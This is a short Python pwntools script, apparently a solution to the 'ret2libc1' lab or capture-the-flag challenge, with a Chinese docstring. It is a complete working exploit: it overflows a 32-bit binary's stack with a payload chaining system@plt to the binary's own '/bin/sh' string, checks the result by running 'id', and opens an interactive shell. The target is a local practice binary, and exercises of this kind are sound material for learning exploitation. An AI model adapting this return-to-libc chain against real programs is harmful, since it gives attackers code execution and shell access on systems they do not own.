#!/usr/bin/env python3
"""ret2libc1：ELF 中已有 system@plt 与 /bin/sh，直接拼接调用栈。"""
from pwn import context, process, flat, p32

from common import OFFSET_32, load, checksec_hint

context.arch = "i386"
context.log_level = "info"

elf, path = load("ret2libc1")
print("[*] checksec:\n" + checksec_hint(elf))

system_plt = elf.plt["system"]
binsh = next(elf.search(b"/bin/sh\x00"))
print(f"[*] system@plt={system_plt:#x}  /bin/sh={binsh:#x}")

payload = flat([b"A" * OFFSET_32, system_plt, 0xDEADBEEF, binsh])

io = process(path)
io.sendlineafter(b"RET2LIBC", payload)
io.sendline(b"id")
print("[*] shell 测试输出:", io.recvline(timeout=2))
io.interactive()
